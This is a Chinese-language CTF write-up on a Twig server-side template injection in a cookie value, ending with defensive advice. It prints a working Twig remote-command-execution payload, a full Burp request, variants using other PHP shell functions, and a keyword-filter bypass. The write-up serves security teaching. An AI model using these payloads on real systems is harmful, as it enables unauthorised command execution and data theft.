# Writeup 4 [BJDCTF2020] Cookie is so stable



## 目录

1. [什么是 SSTI？](#1-什么是-ssti)
2. [如何判断该题目是 SSTI？](#2-如何判断该题目是-ssti)
3. [解题步骤](#3-解题步骤)
4. [Payload 函数深度解析](#4-payload-函数深度解析)
5. [Cookie 参数总结](#5-cookie-参数总结)
6. [防范措施与总结](#6-防范措施与总结)

---

## 1. 什么是 SSTI？

**SSTI（Server-Side Template Injection，服务端模板注入）** 是一种安全漏洞，发生在 Web 应用使用模板引擎（如 Twig、Smarty、Jinja2、Freemarker 等）时，**将用户输入直接拼接到模板内容中**，导致用户输入被模板引擎当作模板代码解析执行。

### 简单示例（Twig 模板）：

```twig
Hello {{ user_input }}
```

如果用户输入 `{{7*7}}`，模板引擎会计算并输出 `Hello 49`，说明存在 SSTI。

### 漏洞危害：

- 读取敏感文件（如 `/flag`、`/etc/passwd`）
- 执行系统命令
- 获取服务器环境变量
- 提权或反弹 Shell

---

## 2. 如何判断该题目是 SSTI？

### 2.1 信息收集

- **题目名称**：Cookie is so stable → 暗示与 Cookie 有关，且 “stable” 可能指模板注入后能稳定执行。

- **访问首页** `index.php`：有一个动态打字效果，没有明显交互点。

- **导航栏链接**：

  - `hint.php` → 未发现有价值目标。

    ![Cookie_01_hint](https://raw.gitcode.com/hengdonghui/pic-blog/raw/main/Cookie_01_hint-1776822966258-8.jpg)

  - `flag.php` → 显示登录表单：`Tell me, Who are you?` + `ID` 输入框。

    ![Cookie_02_flag-1776822981163-11](https://raw.gitcode.com/hengdonghui/pic-blog/raw/main/Cookie_02_flag-1776822981163-11-1776842931947-5.jpg)

### 2.2 测试注入点

在 `flag.php` 的表单中输入 `{{6*6}}` 并提交，页面刷新后显示：

![Cookie_03_flag-1776823443401-18](https://raw.gitcode.com/hengdonghui/pic-blog/raw/main/Cookie_03_flag-1776823443401-18-1776842921912-3.jpg)

同时 URL 地址栏依然是 `/flag.php`，且出现了 `Logout` 按钮。

**结论**：`ID` 参数被解析了，`6*6` 被计算为 `36`，说明存在 SSTI，且模板引擎很可能是 **Twig**（`{{}}` 语法）。

**注意：**发送最终payload的时机是在这个页面，Burp拦截并修改该页面的请求包。

---

## 3. 解题步骤

### 3.1 找到注入点

- 初步测试发现，直接在表单提交 payload 会被某些 WAF 拦截。
- 尝试将 payload 放在 Cookie 中，发现 **`user` Cookie 的值**是真正的注入点。
- **成功方式**：直接 GET 请求 `/flag.php`，在 Cookie 中携带 payload。

### 3.2 构造 Twig RCE payload

Twig 中常用的命令执行 payload：

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag")}}
```

### 3.3 发送最终请求（Burp Repeater）

```http
GET /flag.php HTTP/1.1
Host: 4c9d9d3d-3d40-4f06-ad10-b5a256962310.node5.buuoj.cn:81
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9,zh-TW;q=0.8,zh-HK;q=0.7,en-US;q=0.6,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://4c9d9d3d-3d40-4f06-ad10-b5a256962310.node5.buuoj.cn:81/flag.php
Connection: keep-alive
Cookie: PHPSESSID=d68feee5d09d0e7b386734ff0c78b32d; user={{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag")}}
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

### 3.4 获取 flag

Burp的响应报文：

```html
HTTP/1.1 200 OK
Server: openresty
Date: Wed, 22 Apr 2026 05:10:51 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
Vary: Accept-Encoding
X-Powered-By: PHP/7.3.13
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Cache-Control: no-cache
Content-Length: 2522

<!DOCTYPE html>
<html>
	<head>
		<title>
			Cookie_is_so_subtle!
		</title>
		<meta charset="utf-8" name="viewport" content="width=device-width, initial-scale=1.0">
		<!-- Bootstrap -->
		<link href="bootstrap/css/bootstrap.min.css" rel="stylesheet" media="screen">
		<link href="css/shana_flag.css" rel="stylesheet" media="screen">
		<script src="jquery/jquery-3.3.1.min.js"></script>
		<script src="bootstrap/js/bootstrap.min.js"></script>

		<!-- HTML5 Shim and Respond.js IE8 support of HTML5 elements and media
        queries -->
        <!-- WARNING: Respond.js doesn't work if you view the page via file://
        -->
        <!--[if lt IE 9]>
            <script src="http://labfile.oss.aliyuncs.com/html5shiv/3.7.0/html5shiv.js">
            </script>
            <script src="http://labfile.oss.aliyuncs.com/respond.js/1.3.0/respond.min.js">
            </script>
        <![endif]-->
    </head>

    <body>

    	<nav class="navbar navbar-default navbar-static-top nav1">
			<div class="container-fluid">
				<div class="navbar-header ul-head0">
				    <button class="navbar-toggle collapsed" data-target=".navbar-collapse" data-toggle="collapse" type="button">
				    	<span class="icon-bar"></span>
				    	<span class="icon-bar"></span>
				    	<span class="icon-bar"></span>
				    </button>
				    <a href="index.php" class="navbar-brand">BJDCTF</a>
				</div>

				<div class="navbar-collapse collapse nav2" aria-expanded="false" style="height: 0px">
				    <ul class="nav navbar-nav ul-head1">
				    	<li class=""><a href="flag.php">Flag</a></li>
				    	<li class=""><a href="hint.php">Hint</a></li>
				    </ul>

				    <ul class="nav navbar-nav navbar-right ul-head2">
                    	<li class=""><a href="index.php">@Shana</a></li>
               		</ul>
				</div>
			</div>	
		</nav><div class="container panel1">
					<div class="row">
					<div class="col-md-4">	
					</div>
					<div class="col-md-4">
					<div class="jumbotron pan">  <div class="form-group log">
							<label><h2>Hello flag{545141d0-11b0-45e6-9b11-f0e8eabb3876}</h2></label>
						</div> 	<div class="row pt-3">
						<div class="col-md-12">
		  					<a href="logout.php"><button type="submit" form="form1" name="Logout" value="logout" class="btn btn-default float-right" >Logout</button></a>
		  				</div>
		  			</div>
							
					</div>
					</div>
					<div class="col-md-4">	
					</div>
					</div>
				</div>
	</body>
</html>
```

**获得Flag：**

第69行：`flag{545141d0-11b0-45e6-9b11-f0e8eabb3876}`

---

## 4. Payload 函数深度解析

最终 payload 分为两部分，利用了 Twig 内部机制实现任意系统命令执行。

### 4.1 `_self.env`

- **语法**：`_self.env`
- **说明**：`_self` 是 Twig 中代表当前模板对象的变量，`env` 是其属性，代表 Twig 环境对象（`Twig_Environment`）。
- **作用**：通过 `_self.env` 可以访问 Twig 内部的核心功能，包括过滤器、函数、扩展等。
- **漏洞利用**：攻击者获取 `env` 对象后，可以调用其内部方法修改模板行为，这是绕过沙箱的关键。

### 4.2 `registerUndefinedFilterCallback()`

- **语法**：`registerUndefinedFilterCallback(callable $callable)`

- **参数说明**：

  - `$callable`：一个 PHP 可调用函数（如 `"exec"`、`"system"`、`"passthru"`）

- **作用**：当模板中使用一个未定义的过滤器时，Twig 会调用这里注册的回调函数来处理。

- **示例**：

  ```twig
  {{_self.env.registerUndefinedFilterCallback("exec")}}
  ```

  执行后，任何未定义过滤器都会尝试调用 `exec()` 函数。

- **漏洞原理**：

  Twig 允许开发者注册一个回调函数来处理未定义的过滤器。攻击者可以将这个回调函数设置为危险函数（如 `exec`、`system`）。之后，当攻击者故意调用一个不存在的过滤器时，该危险函数就会被触发，并且**过滤器的参数会被直接传递给危险函数**。

- **攻击方式：**

  1. 注册危险函数为回调函数。
  2. 故意调用一个不存在的过滤器，并将恶意的系统命令作为参数传入。
  3. 系统命令被执行。

### 4.3 `getFilter()`

- **语法**：`getFilter(string $name)`

- **参数说明**：

  - `$name`：过滤器名称（一般都是不存在的名称，这样才能触发回调函数，即危险函数）

- **作用**：获取指定名称的过滤器。如果过滤器不存在且已注册了 `UndefinedFilterCallback`，则会触发回调函数。

- **示例**：

  ```twig
  {{_self.env.getFilter("cat /flag")}}
  ```

  由于 `"cat /flag"` 不是一个有效的过滤器名称，会触发之前注册的回调函数 `exec()`，并传入参数 `"cat /flag"`。

- **漏洞利用**：

  结合 `registerUndefinedFilterCallback`，`getFilter` 可以执行任意的系统命令。攻击者将命令字符串伪装成过滤器的名称，该字符串会作为参数传递给 `exec()` 函数。

### 4.4 完整攻击链

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("cat /flag")}}
```

1. 第一行：将 `exec` 注册为未定义过滤器的回调函数。
2. 第二行：尝试获取名为 `"cat /flag"` 的过滤器（该过滤器不存在）。
3. Twig 发现过滤器未定义，调用之前注册的回调函数 `exec()，并把“cat /flag”作为参数传递给exec函数，形成：exec("cat /flag")`。
4. 系统执行 `cat /flag` 命令，读取 flag 文件内容。
5. 命令输出被 Twig 渲染到页面中：

![Cookie_04_logout-1776840743250-1](https://raw.gitcode.com/hengdonghui/pic-blog/raw/main/Cookie_04_logout-1776840743250-1-1776842878879-1.jpg)

### 4.5 可能被利用的其他危险函数

|    函数名    | 作用                   | Payload 示例                                                 |
| :----------: | ---------------------- | ------------------------------------------------------------ |
|   `system`   | 执行命令并输出结果     | `{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}` |
|  `passthru`  | 执行命令并输出原始结果 | `{{_self.env.registerUndefinedFilterCallback("passthru")}}{{_self.env.getFilter("ls /")}}` |
| `shell_exec` | 执行命令，返回字符串   | `{{_self.env.registerUndefinedFilterCallback("shell_exec")}}{{_self.env.getFilter("cat /flag")}}` |

### 4.6 绕过关键词过滤的技巧

如果 `exec`、`system` 等被拦截，可以使用字符串拼接：

```twig
{{_self.env.registerUndefinedFilterCallback("ex" ~ "ec")}}
{{_self.env.getFilter("cat /fla" ~ "g")}}
```

---

## 5. Cookie 参数总结（本题环境）

通过 Burp 抓包和浏览器开发者工具观察，本题涉及以下 Cookie：

|      参数名       | 值                                                           | 作用说明                                                     |
| :---------------: | ------------------------------------------------------------ | ------------------------------------------------------------ |
|    `PHPSESSID`    | d68feee5d09d0e7b386734ff0c78b32d                             | PHP 会话 ID，用于维持用户登录状态。                          |
|    **`user`**     | `{{_self.env.registerUndefinedFilterCallback("exec")}}{{...}}` | **注入点**。后端会解析该参数的值（Twig 模板），并执行其中的代码。 |
| `admin`（测试用） | `1`                                                          | 测试身份伪造的时候添加的，但本题不需要。                     |

**关键点：**

- **注入点在 Cookie 的 `user` 值**，而不是名称。
- `PHPSESSID` 仅用于维持会话，不影响 SSTI 攻击。
- 攻击成功后，页面会显示 `Hello flag{xxx}`，并且出现 `Logout` 按钮。
- 发送最终请求报文的最佳时机：在logout页面，刷新页面，Burp拦截到请求报文，转发到Burp的Repeater中，修改这个报文：Cookie中的user的**值**，再Send。

---

## 6. 防范措施与总结

### 6.1 漏洞根本原因

- 开发者将用户可控的输入（Cookie 中的 `user` 值）直接放入了 Twig 模板中进行渲染。
- 未对用户输入进行严格的过滤或转义。
- Twig 环境未启用安全沙箱模式，允许访问 `_self.env` 等内部对象。

### 6.2 防范措施

1. **永远不要将用户输入直接拼接到模板中**。
2. **使用模板引擎的安全模式**：
   - Twig 可以启用沙箱模式：`new Twig_Environment($loader, ['sandbox' => true])`
3. **禁用危险函数**：
   - 在 PHP 中禁用 `exec`、`system`、`passthru`、`shell_exec` 等函数（`disable_functions`）。
4. **输入过滤**：
   - 对用户输入进行严格过滤，移除 `{{`、`}}`、`_self`、`env` 等危险字符串。
5. **最小权限原则**：
   - Web 应用应以低权限用户运行，限制可读写的目录。

### 6.3 总结

本题是一个典型的 **Twig SSTI 注入**，注入点位于 Cookie 的 `user` 参数。通过构造 Twig 的 RCE payload（利用 `registerUndefinedFilterCallback` + `getFilter`），可以执行系统命令读取 `/flag` 文件，最终获得 flag。

**本题 Flag：**`flag{545141d0-11b0-45e6-9b11-f0e8eabb3876}`
